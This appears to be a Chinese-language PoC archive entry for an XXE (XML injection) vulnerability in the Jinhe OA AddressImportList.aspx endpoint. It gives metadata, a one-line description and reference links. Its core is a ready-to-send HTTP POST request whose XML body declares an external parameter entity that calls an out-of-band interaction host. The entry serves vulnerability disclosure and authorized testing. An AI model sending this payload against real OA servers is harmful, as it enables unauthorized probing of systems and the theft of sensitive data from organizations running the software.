---
title: 金和OA AddressImportList.aspx 存在XML注入漏洞
cve: ''
severity: 高危
type: XML注入
vendor: 金和
product: 金和OA
published: '2025-10-22'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-10284.html
biupoc_url: https://poc.biu.life/ti/-jbwMrDjQi-OL0pKMWzU6LAsl-3TnkmQah1AgLaF9hP6h04Ytri4jCY24ZN-xkHWLxkfrh2Zm_tLnU_CxgL7vpNPW9NW0u5DVRZ1FNUWjGU
references:
- https://mrxn.net/jswz/jhsoft-AddressImportList-xxe.html
- https://ddpoc.com/DVB-2025-10284.html
- https://cn-sec.com/archives/4609252.html
- https://mrxn.net/tag/XXE/page/2
---

# 金和OA AddressImportList.aspx 存在XML注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-jbwMrDjQi-OL0pKMWzU6LAsl-3TnkmQah1AgLaF9hP6h04Ytri4jCY24ZN-xkHWLxkfrh2Zm_tLnU_CxgL7vpNPW9NW0u5DVRZ1FNUWjGU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：XML注入
- **影响产品**：金和OA
- **收录日期**：2025-10-22
- **PoC 状态**：Public

## 描述

攻击者可构造恶意请求获取敏感信息。

## PoC

```http
POST /c6/Jhsoft.Web.addressbook/AddressImportList.aspx/ HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 166
Content-Type: application/xml
User-Agent: Mozilla/5.0 (ZZ; Linux x86_64; rv:134.0) Gecko/20100101 Firefox/134.0

<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [
<!ENTITY % remote SYSTEM "http://d3vgo6fmei5a4h23cngghqqgira6guauj.oast.site/xxe_test">
%remote;]>
<root/>
```

独立文件：[`pocs/2025/2025_金和oa-addressimportlist-aspx-存在xml注入漏洞.http`](../../pocs/2025/2025_金和oa-addressimportlist-aspx-存在xml注入漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2025-10284.html
- https://mrxn.net/jswz/jhsoft-AddressImportList-xxe.html
- https://ddpoc.com/DVB-2025-10284.html
- https://cn-sec.com/archives/4609252.html
- https://mrxn.net/tag/XXE/page/2
